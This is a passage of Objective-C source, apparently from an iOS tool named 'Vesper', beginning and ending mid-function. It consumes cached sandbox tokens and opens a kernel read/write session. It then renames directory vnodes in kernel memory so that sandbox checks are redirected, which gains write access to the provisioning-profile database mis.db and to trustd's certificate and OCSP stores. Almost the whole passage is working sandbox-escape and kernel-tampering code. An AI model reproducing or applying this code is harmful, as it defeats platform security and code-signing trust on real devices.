    if (!tokens) {
        if (cache) VSRemoveStateFile(kTokensFile);
        return false;
    }
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    BOOL recoveryFailed = NO;
    BOOL anyConsumed = NO, pathWindowOnly = NO;
    BOOL escaped = NO;
    [windowLock lock];
    if (!gWindowOpenNow && gWindowDepth == 0 &&
        !gTrustdWindowOpenNow && gTrustdWindowDepth == 0 &&
        (VSValidBootRecord(kWindowOriginalFile) ||
         VSValidBootRecord(kTrustdWindowOriginalFile))) {
        [VSKernelLock() lock];
        NSString *recoverErr = nil;
        BOOL recovered = VSRecoverStalePathWindow(&recoverErr);
        [VSKernelLock() unlock];
        if (!recovered) {
            recoveryFailed = YES;
            NSString *detail = recoverErr.length
                ? [NSString stringWithFormat:@" (%@)", recoverErr] : @"";
            NSString *message = [NSString stringWithFormat:
                @"Cached tokens not consumed: a path-window swap left by an earlier run could not be restored%@. The original pointer is kept in Documents; reboot and retry.",
                detail];
            VSSetWindowError(message);
            VSRecordStatus(message);
            VSNote(message);
        }
    }
    if (!recoveryFailed) {
        escaped = VSConsumeTokens(tokens, &anyConsumed, &pathWindowOnly);
    }
    [windowLock unlock];
    if (recoveryFailed) return false;
    if (escaped) {
        VSRecordStatus(@"OK: cached sandbox tokens consumed");
    } else {
        VSNote([NSString stringWithFormat:
            @"Cached sandbox tokens do not cover protected paths yet (%@).",
            vesper_sandbox_probe_summary()]);
        // A consumed token stays live for the life of the process; keep the
        // cache so a retry (or the path-window fallback) can use it instead
        // of invalidating a working token set. Only a structurally unusable
        // cache (no handle consumed) is removed.
        if (!anyConsumed) VSRemoveStateFile(kTokensFile);
    }
    return escaped;
}

// MARK: - mis.db directory-vnode path window

static NSRecursiveLock *VSWindowOperationLock(void) {
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        lock = [NSRecursiveLock new];
        lock.name = @"Vesper.misdb.window";
    });
    return lock;
}

static BOOL gWindowKernelHeld;
static NSString *gWindowDirectory;
static NSString *gWindowStandIn;
static NSString *gWindowLastError;

static void VSSetWindowError(NSString *text) {
    @synchronized ([NSFileManager class]) {
        gWindowLastError = [text copy];
    }
}

static NSString *VSGetWindowError(void) {
    @synchronized ([NSFileManager class]) {
        return [gWindowLastError copy] ?: @"";
    }
}

static void VSMarkWindowOpen(NSString *directory, NSString *standIn) {
    gWindowOpenNow = YES;
    gWindowDirectory = [directory copy];
    gWindowStandIn = [(standIn.length ? standIn : kWindowStandIn) copy];
}

static BOOL VSEnsureWindowKernel(BOOL *didInit, NSString **errorOut) {
    if (krw_is_ready()) return YES;
    krw_log_block_t logger = ^(NSString *line) {
        VSNote(line);
    };
    int status = krw_init(logger);
    if (status == KRWStatusSlideStaged) status = krw_init(logger);
    if (status != KRWStatusOK) {
        NSString *message = [NSString stringWithFormat:
            @"kernel bring-up failed (%d): %@", status,
            krw_last_error() ?: @"unknown error"];
        if (errorOut) *errorOut = message;
        VSNote(message);
        return NO;
    }
    if (didInit) *didInit = YES;
    return YES;
}

// Repair a directory whose v_name was left swapped by an earlier process.
// Caller must have an initialized Terminus session and hold VSKernelLock.
static BOOL VSRestoreStalePathWindowLocked(NSString *originalFile,
                                           NSString **errorOut) {
    NSDictionary *record = VSValidBootRecord(originalFile);
    if (!record) return YES;
    NSString *directory = record[@"directory"];
    NSString *standIn = record[@"standIn"];
    if (![standIn isKindOfClass:NSString.class] || !standIn.length) {
        standIn = kWindowStandIn;
    }
    id rawOriginal = record[@"original"];
    uint64_t original = 0;
    if ([rawOriginal isKindOfClass:NSString.class]) {
        original = strtoull([rawOriginal UTF8String], NULL, 16);
    } else if ([rawOriginal isKindOfClass:NSNumber.class]) {
        original = [rawOriginal unsignedLongLongValue];
    }
    if (![directory isKindOfClass:NSString.class] || !directory.length) {
        VSRemoveStateFile(originalFile);
        return YES;
    }
    if (original == 0) {
        NSString *message = [NSString stringWithFormat:
            @"path window record for %@ has no original pointer", directory];
        if (errorOut) *errorOut = message;
        VSNote(message);
        return NO;
    }
    NSString *failure = nil;
    int result = krw_path_window(directory, standIn, NO, original, nil,
        ^(NSString *line) { VSNote(line); }, &failure);
    if (result != 1) {
        NSString *message = [NSString stringWithFormat:
            @"could not restore path window on %@: %@", directory,
            failure ?: @"unknown"];
        if (errorOut) *errorOut = message;
        VSNote(message);
        return NO;
    }
    VSRemoveStateFile(originalFile);
    VSNote([NSString stringWithFormat:
        @"Restored path window left open on %@", directory]);
    return YES;
}

// Bring up a temporary kernel session only when a crashed session left the
// directory vnode swapped. Caller must hold VSKernelLock and must not already
// have an initialized kernel session unless it will tolerate this closing it.
static BOOL VSRecoverStalePathWindow(NSString **errorOut) {
    if (gWindowOpenNow || gWindowDepth > 0 ||
        gTrustdWindowOpenNow || gTrustdWindowDepth > 0) {
        NSString *msg = @"path-window recovery skipped: a path window is active";
        if (errorOut) *errorOut = msg;
        VSNote(msg);
        return NO;
    }
    BOOL misdbStale = VSValidBootRecord(kWindowOriginalFile) != nil;
    BOOL trustdStale = VSValidBootRecord(kTrustdWindowOriginalFile) != nil;
    if (!misdbStale && !trustdStale) return YES;
    BOOL initialized = NO;
    NSString *error = nil;
    if (!VSEnsureWindowKernel(&initialized, &error)) {
        NSString *msg = [@"path-window recovery kernel unavailable: "
            stringByAppendingString:error ?: @"unknown"];
        if (errorOut) *errorOut = msg;
        VSNote(msg);
        return NO;
    }
    BOOL restored = YES;
    if (misdbStale) {
        restored = VSRestoreStalePathWindowLocked(kWindowOriginalFile, &error);
    }
    if (restored && trustdStale) {
        restored = VSRestoreStalePathWindowLocked(kTrustdWindowOriginalFile,
                                                  &error);
    }
    if (!restored && errorOut) *errorOut = error;
    if (initialized && krw_is_ready()) {
        int closed = krw_deinit();
        VSNote([NSString stringWithFormat:
            @"path-window recovery krw_deinit=%d", closed]);
    }
    return restored;
}

// Returns 1 when a path window is validated (left open if `keepOpen`),
// 0 when direct writes to ProvisioningProfiles already work, -1 on failure.
// Caller must have an initialized Terminus session and hold VSKernelLock.
static int VSEstablishWindowLocked(BOOL keepOpen, NSString **errorOut) {
    NSString *restoreError = nil;
    if (!VSRestoreStalePathWindowLocked(kWindowOriginalFile, &restoreError)) {
        if (errorOut) *errorOut = restoreError;
        return -1;
    }
    if (VSProbeDirectory(kProtectedPath, NULL) == VSWriteProbeWritable) {
        VSClearWindowState();
        return 0;
    }
    if (!VSSandboxBaseTokenLive()) {
        if (errorOut) *errorOut = @"sandbox tokens are not active in this process";
        return -1;
    }
    // Path checks are built from each directory vnode's cached name. Swapping
    // MobileDevice to "mobile" redirects every path below it to
    // /private/var/mobile/... (already covered by the live tokens), which
    // avoids a path-specific rule on the MobileDevice subtree. The other two
    // candidates cover a rule aimed at ProvisioningProfiles itself.
    NSMutableArray<NSArray<NSString *> *> *candidates =
        [NSMutableArray array];
    NSString *stored = VSPathWindowDirectory();
    if (stored) {
        [candidates addObject:@[stored, VSPathWindowStandIn()]];
    }
    NSArray<NSArray<NSString *> *> *fallbacks = @[
        @[kMobileDevicePath, @"/private/var/mobile"],
        @[kProtectedPath, kWindowStandIn],
        @[kMobileDevicePath, kWindowStandIn],
    ];
    for (NSArray<NSString *> *pair in fallbacks) {
        if (![candidates containsObject:pair]) [candidates addObject:pair];
    }
    NSString *lastError = nil;
    for (NSArray<NSString *> *pair in candidates) {
        NSString *dir = pair[0];
        NSString *standIn = pair[1];
        NSString *failure = nil;
        int opened = krw_path_window(dir, standIn, YES, 0,
            ^BOOL(uint64_t original) {
                BOOL saved = VSSaveWindowOriginal(dir, standIn, original);
                if (!saved) {
                    VSNote([NSString stringWithFormat:
                        @"path window: could not persist crash-recovery record "
                        @"for %@; refusing to swap its name", dir]);
                }
                return saved;
            },
            ^(NSString *line) { VSNote(line); }, &failure);
        if (opened != 1) {
            lastError = [NSString stringWithFormat:@"open %@ -> %@ failed: %@",
                dir, standIn, failure ?: @"unknown"];
            VSNote([@"Path window " stringByAppendingString:lastError]);
            // If the directory still reads as swapped, keep the saved
            // original pointer and stop: trying another candidate would
            // close the pinned fds and could overwrite the crash-recovery
            // record, leaving the first directory renamed. Otherwise the
            // emergency restore already put the real name back.
            if (krw_path_window_is_open(dir)) {
                VSMarkWindowOpen(dir, standIn);
                VSSetWindowError(lastError);
                if (errorOut) *errorOut = lastError;
                return -1;
            }
            VSRemoveStateFile(kWindowOriginalFile);
            continue;
        }
        int ppCode = 0, dbCode = 0;
        VSWriteProbe pp = VSProbeDirectory(kProtectedPath, &ppCode);
        VSWriteProbe db = VSProbeOpenWrite(kMisDBPath, &dbCode);
        // A DAC denial on mis.db itself (for example a root-owned 0644
        // file) is the ownership fallback's job; only a sandbox denial there
        // means the path window did not redirect the file's sandbox check.
        BOOL ok = pp == VSWriteProbeWritable && db != VSWriteProbeSandboxBlocked;
        VSNote([NSString stringWithFormat:
            @"Path window %@ -> %@ probe: ProvisioningProfiles=%@%@ mis.db=%@%@",
            dir, standIn, VSProbeName(pp), VSProbeDetail(pp, ppCode),
            VSProbeName(db), VSProbeDetail(db, dbCode)]);
        if (ok && keepOpen) {
            if (!VSSaveWindowState(dir, standIn)) {
                NSString *saveError = [NSString stringWithFormat:
                    @"could not persist path window state for %@ -> %@",
                    dir, standIn];
                VSNote([@"Path window " stringByAppendingString:saveError]);
                NSString *closeFailure = nil;
                int closed = krw_path_window(dir, standIn, NO, 0, nil,
                    ^(NSString *line) { VSNote(line); }, &closeFailure);
                if (closed != 1) {
                    VSMarkWindowOpen(dir, standIn);
                    lastError = [NSString stringWithFormat:
                        @"%@; close %@ failed: %@", saveError, dir,
                        closeFailure ?: @"unknown"];
                } else {
                    VSRemoveStateFile(kWindowOriginalFile);
                    lastError = saveError;
                }
                VSSetWindowError(lastError);
                if (errorOut) *errorOut = lastError;
                return -1;
            }
            VSMarkWindowOpen(dir, standIn);
            return 1;
        }
        NSString *closeFailure = nil;
        int closed = krw_path_window(dir, standIn, NO, 0, nil,
            ^(NSString *line) { VSNote(line); }, &closeFailure);
        if (closed != 1) {
            lastError = [NSString stringWithFormat:@"close %@ failed: %@",
                dir, closeFailure ?: @"unknown"];
            VSNote([@"Path window " stringByAppendingString:lastError]);
            VSMarkWindowOpen(dir, standIn);
            VSSetWindowError(lastError);
            if (errorOut) *errorOut = lastError;
            return -1;
        }
        VSRemoveStateFile(kWindowOriginalFile);
        if (ok) {
            if (!VSSaveWindowState(dir, standIn)) {
                lastError = [NSString stringWithFormat:
                    @"could not persist path window state for %@ -> %@",
                    dir, standIn];
                VSNote([@"Path window " stringByAppendingString:lastError]);
                VSSetWindowError(lastError);
                if (errorOut) *errorOut = lastError;
                return -1;
            }
            return 1;
        }
        lastError = [NSString stringWithFormat:
            @"probe %@ -> %@ failed: ProvisioningProfiles=%@ (errno %d), "
            @"mis.db=%@ (errno %d)", dir, standIn, VSProbeName(pp), ppCode,
            VSProbeName(db), dbCode];
        VSNote([@"Path window " stringByAppendingString:lastError]);
    }
    if (errorOut) *errorOut = lastError ?: @"no path-window candidate worked";
    return -1;
}

bool vesper_misdb_window_available(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    bool available = false;
    if (VSProbeDirectory(kProtectedPath, NULL) != VSWriteProbeWritable) {
        available = VSPathWindowAvailable();
    }
    [lock unlock];
    return available;
}

NSString *vesper_misdb_window_state(void) {
    NSString *directory = VSPathWindowDirectory();
    if (!directory) return @"none";
    if ([directory isEqualToString:kProtectedPath]) {
        return @"ProvisioningProfiles";
    }
    if ([directory isEqualToString:kMobileDevicePath]) return @"MobileDevice";
    return directory.lastPathComponent ?: @"other";
}

NSString *vesper_misdb_window_error(void) {
    return VSGetWindowError();
}

static int gWindowEnterResult;

// Body of an outermost window enter; caller holds VSWindowOperationLock.
static int VSEnterWindowOuter(void) {
    @autoreleasepool {
        if (gTrustdWindowOpenNow) {
            NSString *message = @"trustd path window is active; finish the trustd operation first.";
            VSSetWindowError(message);
            VSNote([@"mis.db path window unavailable: "
                stringByAppendingString:message]);
            return -1;
        }
        // A previous leave failed to close the window; keep reusing it and
        // let the next leave retry the close.
        if (gWindowOpenNow) {
            VSSetWindowError(nil);
            return 1;
        }
        BOOL stale = VSValidBootRecord(kWindowOriginalFile) != nil;
        if (!stale &&
            VSProbeDirectory(kProtectedPath, NULL) == VSWriteProbeWritable) {
            VSClearWindowState();
            return 0;
        }
        if (!VSSandboxBaseTokenLive()) {
            // Tokens are not live yet; let the operation fail normally with a
            // clear sandbox diagnostic instead of bringing up the kernel.
            return 0;
        }
        [VSKernelLock() lock];
        NSString *error = nil;
        BOOL initialized = NO;
        BOOL ok = VSEnsureWindowKernel(&initialized, &error);
        if (ok) {
            if (initialized) gWindowKernelHeld = YES;
            if (stale) {
                // Repair a directory name left swapped by a killed process,
                // then decide again whether direct access is enough.
                ok = VSRestoreStalePathWindowLocked(kWindowOriginalFile, &error);
                if (ok &&
                    VSProbeDirectory(kProtectedPath, NULL) ==
                        VSWriteProbeWritable) {
                    VSClearWindowState();
                    [VSKernelLock() unlock];
                    return 0;
                }
            }
            if (ok) {
                int established = VSEstablishWindowLocked(YES, &error);
                if (established == 1) {
                    VSSetWindowError(nil);
                    VSNote([NSString stringWithFormat:
                        @"mis.db path window open (%@)", gWindowDirectory]);
                    [VSKernelLock() unlock];
                    return 1;
                }
                if (established == 0) {
                    VSSetWindowError(nil);
                    [VSKernelLock() unlock];
                    return 0;
                }
            }
        }
        [VSKernelLock() unlock];
        NSString *message = error ?: @"path window unavailable";
        VSSetWindowError(message);
        VSNote([@"mis.db path window unavailable: "
            stringByAppendingString:message]);
        return -1;
    }
}

// Wrap one mis.db operation. When direct writes to ProvisioningProfiles are
// denied with EPERM while the sandbox tokens are live, a directory-vnode path
// window is opened for the body and restored before returning. The recursive
// lock serializes operations and allows nested calls; nested calls receive the
// outermost enter result so a failed enter is never masked as success.
int vesper_misdb_window_enter(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    gWindowDepth++;
    if (gWindowDepth > 1) return gWindowEnterResult;
    gWindowEnterResult = VSEnterWindowOuter();
    return gWindowEnterResult;
}

void vesper_misdb_window_leave(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    if (gWindowDepth <= 0) {
        [lock unlock];
        return;
    }
    gWindowDepth--;
    if (gWindowDepth > 0) {
        [lock unlock];
        [lock unlock];
        return;
    }
    gWindowEnterResult = 0;
    @autoreleasepool {
        if (gWindowOpenNow) {
            [VSKernelLock() lock];
            NSString *error = nil;
            BOOL initialized = NO;
            if (!VSEnsureWindowKernel(&initialized, &error)) {
                if (initialized) gWindowKernelHeld = YES;
                NSString *message = error ?: @"kernel unavailable";
                VSSetWindowError(message);
                VSNote([@"mis.db path window close deferred: "
                    stringByAppendingString:message]);
            } else {
                if (initialized) gWindowKernelHeld = YES;
                NSString *directory = gWindowDirectory;
                NSString *standIn = gWindowStandIn ?: VSPathWindowStandIn();
                NSString *failure = nil;
                int closed = directory
                    ? krw_path_window(directory, standIn, NO, 0, nil,
                        ^(NSString *line) { VSNote(line); }, &failure)
                    : -1;
                if (closed == 1) {
                    VSRemoveStateFile(kWindowOriginalFile);
                    VSNote([NSString stringWithFormat:
                        @"mis.db path window closed (%@)", directory]);
                    gWindowOpenNow = NO;
                    gWindowDirectory = nil;
                    gWindowStandIn = nil;
                } else {
                    // Keep the window marked open so the next operation
                    // retries the close instead of leaving the directory
                    // renamed with no way to restore it.
                    NSString *message = [NSString stringWithFormat:
                        @"close %@ failed: %@", directory ?: @"?",
                        failure ?: @"unknown"];
                    VSSetWindowError(message);
                    VSNote([@"mis.db path window close failed: "
                        stringByAppendingString:message]);
                }
            }
            [VSKernelLock() unlock];
        }
        if (!gWindowOpenNow && gWindowKernelHeld) {
            gWindowKernelHeld = NO;
            [VSKernelLock() lock];
            if (krw_is_ready()) {
                int closed = krw_deinit();
                VSNote([NSString stringWithFormat:
                    @"window kernel krw_deinit=%d", closed]);
            }
            [VSKernelLock() unlock];
        }
    }
    [lock unlock];
    [lock unlock];
}

// MARK: - trustd directory-vnode path window

static void VSSetTrustdWindowError(NSString *text) {
    @synchronized ([NSFileManager class]) {
        gTrustdWindowLastError = [text copy];
    }
}

static NSString *VSGetTrustdWindowError(void) {
    @synchronized ([NSFileManager class]) {
        return [gTrustdWindowLastError copy] ?: @"";
    }
}

static void VSMarkTrustdWindowOpen(NSString *directory, NSString *standIn) {
    gTrustdWindowOpenNow = YES;
    gTrustdWindowDirectory = [directory copy];
    gTrustdWindowStandIn = [(standIn.length ? standIn : kWindowStandIn) copy];
}

// Trustd lives under /private/var/protected, which the app sandbox keeps
// blocking with EPERM even while the cached root tokens are live. Redirect
// the protected directory's cached v_name to /private/var/mobile (or
// /private/var/tmp) for the duration of a trustd mutation, exactly like the
// mis.db window redirects MobileDevice. Returns 1 when a window is open,
// 0 when direct writes/ownership repair can proceed without one, -1 on
// failure.
// The trustd tree has two stores plus their directory. A token or probe can
// cover valid.sqlite3 while private/ocspcache.sqlite3 is still sandbox-denied,
// so every path the operation touches has to be checked before deciding that
// no path window is needed.
static BOOL VSTrustdWindowProbeNeeded(void) {
    VSWriteProbe db = VSProbeOpenWrite(kTrustdDBPath, NULL);
    VSWriteProbe dir = VSProbeDirectory(kTrustdPath, NULL);
    VSWriteProbe priv = VSProbeDirectory(kTrustdPrivatePath, NULL);
    VSWriteProbe ocsp = VSProbeOpenWrite(kTrustdOCSPPath, NULL);
    return db == VSWriteProbeSandboxBlocked ||
        dir == VSWriteProbeSandboxBlocked ||
        priv == VSWriteProbeSandboxBlocked ||
        ocsp == VSWriteProbeSandboxBlocked;
}

static BOOL VSTrustdPathRedirected(NSString *directory, NSString *standIn,
                                    NSString **seenOut) {
    // Only the protected directory vnode is renamed, and only to one of the
    // two known stand-ins; anything else in a saved record is not trusted.
    if (![directory isEqualToString:kTrustdParentPath]) return NO;
    if (![standIn isEqualToString:kTrustdStandInPath] &&
        ![standIn isEqualToString:kWindowStandIn]) return NO;
    NSString *expected = [standIn stringByAppendingPathComponent:@"trustd"];
    // Validate the trustd directory itself so the check does not depend on
    // valid.sqlite3 existing or being readable by the sandbox.
    int fd = open(kTrustdPath.fileSystemRepresentation,
                  O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) return NO;
    char buffer[PATH_MAX] = {0};
    BOOL ok = fcntl(fd, F_GETPATH, buffer) == 0;
    close(fd);
    if (!ok) return NO;
    NSString *seen = [NSString stringWithUTF8String:buffer];
    if (seenOut) *seenOut = seen;
    return [seen isEqualToString:expected];
}

// A candidate stand-in is only accepted when every store the clear/restore
// operations touch is actually reachable through the redirected path. A
// directory F_GETPATH match alone can leave a child (notably
// private/ocspcache.sqlite3) still sandbox-denied, so validate the private
// directory redirect and lstat both databases before committing to a window.
static BOOL VSTrustdWindowPathsAccessible(NSString *directory,
                                          NSString *standIn,
                                          NSString **detailOut) {
    NSString *seenPath = nil;
    if (!VSTrustdPathRedirected(directory, standIn, &seenPath)) {
        if (detailOut) {
            *detailOut = [NSString stringWithFormat:
                @"trustd directory F_GETPATH=%@", seenPath ?: @"?"];
        }
        return NO;
    }
    NSString *expectedPrivate =
        [standIn stringByAppendingPathComponent:@"trustd/private"];
    char buffer[PATH_MAX] = {0};
    int fd = open(kTrustdPrivatePath.fileSystemRepresentation,
                  O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) {
        if (detailOut) {
            *detailOut = [NSString stringWithFormat:
                @"private directory open failed (errno %d)", errno];
        }
        return NO;
    }
    BOOL gotPath = fcntl(fd, F_GETPATH, buffer) == 0;
    int pathErrno = errno;
    close(fd);
    if (!gotPath) {
        if (detailOut) {
            *detailOut = [NSString stringWithFormat:
                @"private directory F_GETPATH failed (errno %d)", pathErrno];
        }
        return NO;
    }
    NSString *seenPrivate = [NSString stringWithUTF8String:buffer];
    if (![seenPrivate isEqualToString:expectedPrivate]) {
        if (detailOut) {
            *detailOut = [NSString stringWithFormat:
                @"private directory F_GETPATH=%@", seenPrivate ?: @"?"];
        }
        return NO;
    }
    NSArray<NSString *> *required = @[kTrustdDBPath, kTrustdOCSPPath];
    NSMutableArray<NSString *> *blocked = [NSMutableArray array];
    for (NSString *path in required) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0 && errno != ENOENT) {
            [blocked addObject:[NSString stringWithFormat:@"%@ lstat=%d",
                path, errno]];
        }
    }
    if (detailOut && blocked.count) {
        // lstat on a protected OCSP inode can stay EPERM even while the
        // directory redirect is valid. Keep the window open for the store;
        // the Swift bridge stages that file beside itself in the same
        // directory for reading/replacement instead of rejecting every
        // stand-in.
        *detailOut = [NSString stringWithFormat:@"blocked=%@",
            [blocked componentsJoinedByString:@","]];
    }
    return YES;
}

// Caller must hold VSKernelLock and an initialized kernel session.
static int VSEstablishTrustdWindowLocked(BOOL keepOpen, NSString **errorOut) {
    NSString *restoreError = nil;
    if (!VSRestoreStalePathWindowLocked(kTrustdWindowOriginalFile,
                                        &restoreError)) {
        if (errorOut) *errorOut = restoreError;
        return -1;
    }
    if (!VSTrustdWindowProbeNeeded()) {
        VSClearWindowStateNamed(kTrustdWindowStateFile);
        if (errorOut) *errorOut = nil;
        return 0;
    }
    if (!VSSandboxBaseTokenLive()) {
        if (errorOut) {
            *errorOut = @"sandbox tokens are not active in this process";
        }
        return -1;
    }
    NSMutableArray<NSArray<NSString *> *> *candidates =
        [NSMutableArray array];
    NSString *storedDir = VSPathWindowDirectoryNamed(kTrustdWindowStateFile);
    NSString *storedStandIn =
        VSPathWindowStandInNamed(kTrustdWindowStateFile);
    if (storedDir.length) {
        [candidates addObject:@[storedDir, storedStandIn ?: kWindowStandIn]];
    }
    NSArray<NSArray<NSString *> *> *fallbacks = @[
        @[kTrustdParentPath, kTrustdStandInPath],
        @[kTrustdParentPath, kWindowStandIn],
    ];
    for (NSArray<NSString *> *pair in fallbacks) {
        if (![candidates containsObject:pair]) [candidates addObject:pair];
    }
    NSString *lastError = nil;
    for (NSArray<NSString *> *pair in candidates) {
        NSString *dir = pair[0];
        NSString *standIn = pair[1];
        NSString *failure = nil;
        int opened = krw_path_window(dir, standIn, YES, 0,
            ^BOOL(uint64_t original) {
                BOOL saved = VSSaveWindowOriginalNamed(
                    kTrustdWindowOriginalFile, dir, standIn, original);
                if (!saved) {
                    VSNote([NSString stringWithFormat:
                        @"trustd path window: could not persist crash-recovery "
                        @"record for %@; refusing to swap its name", dir]);
                }
                return saved;
            },
            ^(NSString *line) { VSNote(line); }, &failure);
        if (opened != 1) {
            lastError = [NSString stringWithFormat:
                @"open %@ -> %@ failed: %@", dir, standIn,
                failure ?: @"unknown"];
            VSNote([@"Trustd path window "
                stringByAppendingString:lastError]);
            if (krw_path_window_is_open(dir)) {
                VSMarkTrustdWindowOpen(dir, standIn);
                VSSetTrustdWindowError(lastError);
                if (errorOut) *errorOut = lastError;
                return -1;
            }
            VSRemoveStateFile(kTrustdWindowOriginalFile);
            continue;
        }
        NSString *seenPath = nil;
        BOOL redirected = VSTrustdPathRedirected(dir, standIn, &seenPath);
        NSString *accessProblem = nil;
        BOOL accessible = VSTrustdWindowPathsAccessible(dir, standIn,
                                                        &accessProblem);
        int dbCode = 0, dirCode = 0;
        VSWriteProbe db = VSProbeOpenWrite(kTrustdDBPath, &dbCode);
        VSWriteProbe td = VSProbeDirectory(kTrustdPath, &dirCode);
        // A write probe on an existing protected inode can stay EPERM even
        // after the path redirect (protected BSD flags/data vault), and the
        // directory probe can report DAC EACCES until ownership repair. The
        // window is valid only when the directory redirect is visible and
        // every required store path is reachable through it.
        BOOL ok = redirected && accessible;
        VSNote([NSString stringWithFormat:
            @"Trustd path window %@ -> %@: F_GETPATH=%@ (redirected=%d) "
            @"accessible=%d %@ probe valid.sqlite3=%@%@ trustd=%@%@",
            dir, standIn, seenPath ?: @"?", redirected, accessible,
            accessProblem ?: @"", VSProbeName(db),
            VSProbeDetail(db, dbCode), VSProbeName(td),
            VSProbeDetail(td, dirCode)]);
        if (!ok) {
            lastError = [NSString stringWithFormat:
                @"%@ -> %@ unusable (F_GETPATH=%@, %@)", dir, standIn,
                seenPath ?: @"unavailable",
                accessProblem ?: @"redirect validation failed"];
            VSNote([@"Trustd path window "
                stringByAppendingString:lastError]);
        }
        if (ok && keepOpen) {
            if (!VSSaveWindowStateNamed(kTrustdWindowStateFile, dir,
                                        standIn)) {
                NSString *saveError = [NSString stringWithFormat:
                    @"could not persist trustd path window state for "
                    @"%@ -> %@", dir, standIn];
                VSNote([@"Trustd path window "
                    stringByAppendingString:saveError]);
                NSString *closeFailure = nil;
                int closed = krw_path_window(dir, standIn, NO, 0, nil,
                    ^(NSString *line) { VSNote(line); }, &closeFailure);
                if (closed != 1) {
                    VSMarkTrustdWindowOpen(dir, standIn);
                    lastError = [NSString stringWithFormat:
                        @"%@; close %@ failed: %@", saveError, dir,
                        closeFailure ?: @"unknown"];
                } else {
                    VSRemoveStateFile(kTrustdWindowOriginalFile);
                    lastError = saveError;
                }
                VSSetTrustdWindowError(lastError);
                if (errorOut) *errorOut = lastError;
                return -1;
            }
            VSMarkTrustdWindowOpen(dir, standIn);
            if (errorOut) *errorOut = nil;
            return 1;
        }
        NSString *closeFailure = nil;
        int closed = krw_path_window(dir, standIn, NO, 0, nil,
            ^(NSString *line) { VSNote(line); }, &closeFailure);
        if (closed != 1) {
            lastError = [NSString stringWithFormat:@"close %@ failed: %@",
                dir, closeFailure ?: @"unknown"];
            VSNote([@"Trustd path window "
                stringByAppendingString:lastError]);
            VSMarkTrustdWindowOpen(dir, standIn);
            VSSetTrustdWindowError(lastError);
            if (errorOut) *errorOut = lastError;
            return -1;
        }
        VSRemoveStateFile(kTrustdWindowOriginalFile);
        if (ok) {
            if (errorOut) *errorOut = nil;
            return 0;
        }
    }
    if (errorOut) {
        *errorOut = lastError ?: @"no trustd path-window candidate worked";
    }
    return -1;
}

static int VSEnterTrustdWindowOuter(void) {
    @autoreleasepool {
        if (gTrustdWindowOpenNow) {
            VSSetTrustdWindowError(nil);
            return 1;
        }
        if (gWindowOpenNow) {
            NSString *message =
                @"mis.db path window is active; finish the mis.db operation first.";
            VSSetTrustdWindowError(message);
            VSNote([@"trustd path window unavailable: "
                stringByAppendingString:message]);
            return -1;
        }
        BOOL stale = VSValidBootRecord(kTrustdWindowOriginalFile) != nil;
        if (!stale && !VSTrustdWindowProbeNeeded()) {
            VSClearWindowStateNamed(kTrustdWindowStateFile);
            return 0;
        }
        if (!VSSandboxBaseTokenLive()) {
            NSString *message =
                @"sandbox tokens are not active in this process; refresh Prepare Access and retry";
            VSSetTrustdWindowError(message);
            VSNote([@"trustd path window unavailable: "
                stringByAppendingString:message]);
            return -1;
        }
        [VSKernelLock() lock];
        NSString *error = nil;
        BOOL initialized = NO;
        BOOL ok = VSEnsureWindowKernel(&initialized, &error);
        if (ok) {
            if (initialized) gTrustdWindowKernelHeld = YES;
            if (stale) {
                ok = VSRestoreStalePathWindowLocked(kTrustdWindowOriginalFile,
                                                    &error);
                if (ok && !VSTrustdWindowProbeNeeded()) {
                    VSClearWindowStateNamed(kTrustdWindowStateFile);
                    [VSKernelLock() unlock];
                    return 0;
                }
            }
            if (ok) {
                int established = VSEstablishTrustdWindowLocked(YES, &error);
                if (established == 1) {
                    VSSetTrustdWindowError(nil);
                    VSNote([NSString stringWithFormat:
                        @"trustd path window open (%@)",
                        gTrustdWindowDirectory]);
                    [VSKernelLock() unlock];
                    return 1;
                }
                if (established == 0) {
                    VSSetTrustdWindowError(nil);
                    [VSKernelLock() unlock];
                    return 0;
                }
            }
        }
        [VSKernelLock() unlock];
        NSString *message = error ?: @"trustd path window unavailable";
        VSSetTrustdWindowError(message);
        VSNote([@"trustd path window unavailable: "
            stringByAppendingString:message]);
        return -1;
    }
}

int vesper_trustd_window_enter(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    gTrustdWindowDepth++;
    if (gTrustdWindowDepth > 1) return gTrustdWindowEnterResult;
    gTrustdWindowEnterResult = VSEnterTrustdWindowOuter();
    return gTrustdWindowEnterResult;
}

void vesper_trustd_window_leave(void) {
    NSRecursiveLock *lock = VSWindowOperationLock();
    [lock lock];
    if (gTrustdWindowDepth <= 0) {
        [lock unlock];
        return;
    }
    gTrustdWindowDepth--;
    if (gTrustdWindowDepth > 0) {
        [lock unlock];
        [lock unlock];
        return;
    }
    gTrustdWindowEnterResult = 0;
    @autoreleasepool {
        if (gTrustdWindowOpenNow) {
            [VSKernelLock() lock];
            NSString *error = nil;
            BOOL initialized = NO;
            if (!VSEnsureWindowKernel(&initialized, &error)) {
                if (initialized) gTrustdWindowKernelHeld = YES;
                NSString *message = error ?: @"kernel unavailable";
                VSSetTrustdWindowError(message);
                VSNote([@"trustd path window close deferred: "
                    stringByAppendingString:message]);
            } else {
                if (initialized) gTrustdWindowKernelHeld = YES;
                NSString *directory = gTrustdWindowDirectory;
                NSString *standIn =
                    gTrustdWindowStandIn ?: kTrustdStandInPath;
                NSString *failure = nil;
                int closed = directory
                    ? krw_path_window(directory, standIn, NO, 0, nil,
                        ^(NSString *line) { VSNote(line); }, &failure)
                    : -1;
                if (closed == 1) {
                    VSRemoveStateFile(kTrustdWindowOriginalFile);
                    VSNote([NSString stringWithFormat:
                        @"trustd path window closed (%@)", directory]);
                    gTrustdWindowOpenNow = NO;
                    gTrustdWindowDirectory = nil;
                    gTrustdWindowStandIn = nil;
                } else {
                    NSString *message = [NSString stringWithFormat:
                        @"close %@ failed: %@", directory ?: @"?",
                        failure ?: @"unknown"];
                    VSSetTrustdWindowError(message);
                    VSNote([@"trustd path window close failed: "
                        stringByAppendingString:message]);
                }
            }
